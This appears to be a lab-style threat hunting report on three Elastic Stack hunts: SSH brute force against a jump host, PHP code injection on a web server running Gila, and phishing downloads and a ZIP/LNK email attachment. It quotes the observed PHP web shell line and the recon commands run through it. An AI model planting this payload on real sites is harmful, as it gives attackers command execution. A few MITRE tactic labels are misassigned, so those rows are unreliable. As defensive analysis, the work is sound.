# Threat Hunting Report: Initial User or Host Compromise

**Description**: Hunting Suspicious Activities Indicating Initial User or Host Compromise

## Introduction

This project documents a threat hunting investigation performed in Elastic Stack. The objective was to identify suspicious host and network activities that could indicate an initial compromise of a workstation or server within an enterprise environment.

---

## Hunt Scenario 1 - SSH Brute Force Against JUMPHOST

### Objective

Identify signs of initial access through SSH brute-force attempts targeting the organization's bastion server.

### Data Source

| Source | Index |
| :--- | :--- |
| Linux Authentication Logs | `filebeat-*` |
| Host | `JUMPHOST` |
| Date Investigated | `2023-07-03` |

---

### Hunting Hypothesis

An external threat actor may have attempted to gain unauthorized access to the JUMPHOST server by performing repeated SSH authentication attempts against privileged accounts.

---

### Investigation Methodology

The hunt began by analyzing failed SSH authentication events recorded on the JUMPHOST server.

**KQL Query:**

```text
host.name: jumphost
AND event.category: authentication
AND system.auth.ssh.event: Failed
```

The query was used to identify abnormal authentication activity by grouping results according to:
- `source.ip`
- `user.name`
- count of events

---

### Findings

The analysis revealed two external IP addresses generating an unusually high volume of failed authentication attempts.

| Source IP | Target User | Failed Attempts |
| :--- | :--- | :--- |
| `167.71.198.43` | `dev` | 1133 |
| `218.92.0.115` | `root` | 746 |

The number of failures significantly exceeded normal authentication patterns and strongly suggests a brute-force attack.

---

### Evidence

![Failed Authentication](failed-authentication.jpg)

**Observations:**
- Repeated failed SSH logins.
- Multiple attempts against privileged accounts.
- Activity originated from external IP addresses.
- Volume consistent with credential attack behaviour.

---

### Validation of Compromise

To determine whether the brute-force attempt succeeded, successful SSH authentications were reviewed.

**KQL Query:**

```text
host.name: jumphost AND event.category: authentication
AND system.auth.ssh.event: Accepted AND source.ip: (167.71.198.43 OR 218.92.0.115)
```

---

### Results

The investigation confirmed a successful SSH login from:

| Source IP | Account | Status |
| :--- | :--- | :--- |
| `167.71.198.43` | `dev` | Accepted |

The attacker successfully authenticated to the JUMPHOST server using valid credentials associated with the **dev** account.

---

### Evidence

![Successful Authentication](successful-authentication.jpg)

**Observations:**
- Successful authentication immediately follows a large volume of failed login attempts.
- Strong indication that credentials were guessed or obtained through brute-force activity.
- Adversary established an initial foothold inside the environment.

---

### MITRE ATT&CK Mapping

| Tactic | Technique | ID |
| :--- | :--- | :--- |
| Initial Access | Valid Accounts | `T1078` |
| Credential Access | Brute Force | `T1110` |

---

### Threat Hunter Assessment

The investigation identified a successful brute-force attack against the JUMPHOST server.

Evidence suggests that the external IP address **167.71.198.43** performed more than one thousand failed authentication attempts before successfully accessing the account **dev**.

The successful login establishes a confirmed foothold within the environment and should trigger further investigation focusing on:
- Commands executed after login
- Persistence mechanisms
- Lateral movement attempts
- Network connections initiated from JUMPHOST

---

## Hunt Scenario 2 - Remote Code Execution on WEB01

### Objective

Identify evidence of web application exploitation leading to remote code execution on the public-facing server WEB01.

### Data Source

| Source | Index |
| :--- | :--- |
| Network Traffic | `packetbeat-*` |
| Target Host | `WEB01` |
| Protocol | `HTTP` |
| Date Investigated | `2023-07-03` |

---

### Hunting Hypothesis

An external attacker may have exploited a vulnerable web application hosted on WEB01 to gain code execution capabilities on the server.

---

### Investigation Methodology

The investigation began by reviewing HTTP traffic directed at the web server.

**KQL Query:**

```text
host.name: web01 AND network.protocol: http AND destination.port: 80
```

**Table visualization fields:**
- `source.ip`
- `http.response.status_code`
- count of records

---

### Initial Findings

Analysis revealed an unusually large volume of HTTP 404 responses originating from a single external IP address.

| Source IP | HTTP Status | Requests |
| :--- | :--- | :--- |
| `167.71.198.43` | `404` | 6742 |

The excessive number of failed requests suggests directory and file enumeration activity.

---

### Evidence

![RCE on Web01 Debut](remote-code-execution-on-web01-debut.jpg)

**Key Indicators:**
- Large number of HTTP 404 responses.
- Single external source performing requests.
- Activity consistent with web reconnaissance.

---

### Enumeration Analysis

To identify the attacker's tooling and targets, the following query was executed:

```text
host.name: web01 AND network.protocol: http AND destination.port: 80
AND source.ip: 167.71.198.43 AND http.response.status_code: 404
```

**Additional fields:**
- `query`
- `user_agent.original`
- `url.query`

---

### Findings

The user-agent revealed the use of:

```text
gobuster 2.0.1
```

The attacker performed automated directory enumeration across the web application.

Several requests focused on the endpoint:

```text
/gila
```

indicating a potentially interesting target discovered during reconnaissance.

---

### Evidence

![RCE on Web01 GoBuster](remote-code-execution-on-Web01-GoBuster.jpg)

---

### Exploitation Analysis

After discovering the `/gila` endpoint, the attacker shifted activity toward successful responses.

**KQL Query:**

```text
host.name: web01 AND network.protocol: http AND destination.port: 80
AND source.ip: 167.71.198.43 AND http.response.status_code: (200 OR 301 OR 302)
```

The events were sorted chronologically to reconstruct the attack sequence.

---

### Findings

The attacker successfully accessed the Gila application and submitted malicious requests containing PHP code.

**Observed payload:**

```php
<?php system($_GET['x']); include 'src/core/bootstrap.php'; ?>
```

**Subsequent requests included:**

```text
x=whoami
x=id
x=hostname
x=ifconfig
```

These commands are commonly used to:
- identify the running user;
- enumerate privileges;
- identify the host;
- gather network configuration details.

The sequence confirms successful command execution on the target server.

---

### Evidence

![RCE on Web01 GoBuster Gila](remote-code-execution-on-Web01-GoBuster-gila.jpg)

---

### Timeline of Attack

| Phase | Description |
| :--- | :--- |
| Reconnaissance | Directory enumeration using Gobuster |
| Discovery | Identification of `/gila` endpoint |
| Exploitation | PHP code injection detected |
| Execution | Successful execution of system commands |
| Foothold | Attacker gains code execution capability on WEB01 |

---

### MITRE ATT&CK Mapping

| Tactic | Technique | ID |
| :--- | :--- | :--- |
| Reconnaissance | Active Scanning | `T1595` |
| Initial Access | Exploit Public-Facing Application | `T1190` |
| Execution | Command and Scripting Interpreter | `T1059` |
| Discovery | System Owner/User Discovery | `T1033` |
| Discovery | System Network Configuration Discovery | `T1016` |

---

### Threat Hunter Assessment

The investigation confirmed a successful exploitation of the Gila web application hosted on WEB01.

Evidence shows that the threat actor performed extensive directory enumeration using Gobuster before identifying the `/gila` endpoint. The attacker then exploited a vulnerability allowing arbitrary command execution through malicious PHP code, enabling remote command execution on the web server.

This activity represents a confirmed compromise of WEB01 and should trigger immediate containment and forensic investigation.

## Hunt Scenario 3 - Phishing Links and Malicious Attachments

### Objective

Identify phishing-related activity involving suspicious file downloads and malicious email attachments on employee workstations.

### Data Source

| Source | Index |
| :--- | :--- |
| Sysmon Events | `winlogbeat-*` |
| Event ID | `11` (File Create) |
| Date Investigated | `2023-07-03` |

---

### Hunting Hypothesis

A user may have interacted with a phishing email or malicious website, resulting in the download or execution of suspicious files on corporate workstations.

---

### Investigation Part 1 - Suspicious Files Downloaded Through Chrome

#### Query

```text
host.name: WKSTN-* AND process.name: chrome.exe AND winlog.event_id: 11
```

#### Fields Reviewed

- `winlog.computer_name`
- `winlog.event_data.User`
- `file.path`

Temporary Chrome files (`*.tmp`) were excluded from the analysis.

#### Findings

Several suspicious executable files were downloaded by users.

| User | Workstation | Suspicious File |
| :--- | :--- | :--- |
| `THREATHUNTING\clifford.miller` | `WKSTN-1` | `chrome.exe` |
| `THREATHUNTING\clifford.miller` | `WKSTN-1` | `microsoft.hta` |
| `THREATHUNTING\bill.hawkins` | `WKSTN-2` | `update.exe` |

#### Evidence

![Files Downloaded Using Chrome](Chrome-downloads.jpg)

**Observations:**

The filenames raise immediate concerns:
- `chrome.exe` impersonates legitimate software.
- `microsoft.hta` uses the HTA format, commonly abused by attackers.
- `update.exe` masquerades as a software update.

All three files were downloaded directly through Google Chrome, indicating possible phishing link interaction.

#### Threat Hunting Assessment

The presence of executable files within user download folders is highly suspicious.

**Particularly concerning:**

```text
chrome.exe
microsoft.hta
update.exe
```

These file types frequently appear in phishing campaigns and malware delivery chains.

The next investigative step should be examining:
- child processes
- command-line arguments
- network activity
- persistence mechanisms

generated after execution.

---

### Investigation Part 2 - Suspicious Outlook Attachment

#### Query

```text
host.name: WKSTN-* AND process.name: OUTLOOK.EXE AND winlog.event_id: 11
```

#### Purpose

Identify files extracted or opened from Microsoft Outlook.

#### Findings

A ZIP archive was accessed on:

```text
WKSTN-2.threathunting.thm
```

**Path observed:**

```text
C:\Users\bill.hawkins\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\...\Update.zip
```

#### Evidence

![Files Opened Using Outlook](outlook-attachment.jpg)

**Observations:**

The archive was extracted through Outlook's temporary cache directory.

This indicates the attachment was opened directly from an email message rather than downloaded manually from a website.

---

### Investigation Part 3 - Archive Contents Analysis

#### Query

```text
host.name: WKSTN-*
AND *Update.zip*
```

#### Findings

The archive contained a shortcut file:

```text
update.lnk
```

#### Why This Is Suspicious

Threat actors frequently use:

```text
.zip → .lnk → PowerShell / CMD → Malware
```

chains because:
- ZIP archives bypass email filters;
- shortcut files appear harmless to users;
- LNK files can launch hidden commands;
- endpoint users often mistake them for documents.

#### Attack Chain Reconstruction

```text
         Phishing Email
               │
               ▼
     Update.zip Attachment
               │
               ▼
          update.lnk
               │
               ▼
    User Executes Shortcut
               │
               ▼
   Malicious Process Spawned
               │
               ▼
  Potential Malware Infection
```

---

### MITRE ATT&CK Mapping

| Tactic | Technique | ID |
| :--- | :--- | :--- |
| Initial Access | Phishing | `T1566` |
| Initial Access | Spearphishing Attachment | `T1566.001` |
| User Execution | Malicious File | `T1204.002` |
| Defense Evasion | Archive Collected Data | `T1560` |
| Execution | Command and Scripting Interpreter (suspected) | `T1059` |

---

### Threat Hunter Assessment

The investigation identified two likely phishing-related infection vectors:

#### Workstation 1

User **clifford.miller** downloaded:
- `chrome.exe`
- `microsoft.hta`

Both files are commonly associated with malware delivery and require further behavioural analysis.

#### Workstation 2

User **bill.hawkins** opened an Outlook attachment named:

```text
Update.zip
```

which contains:

```text
update.lnk
```

The use of a shortcut file inside a ZIP archive strongly resembles a phishing-based malware delivery technique.

At this stage, evidence suggests a probable successful phishing interaction on `WKSTN-2`. The immediate next step is to identify the process launched by `update.lnk` and determine whether additional payloads were executed.
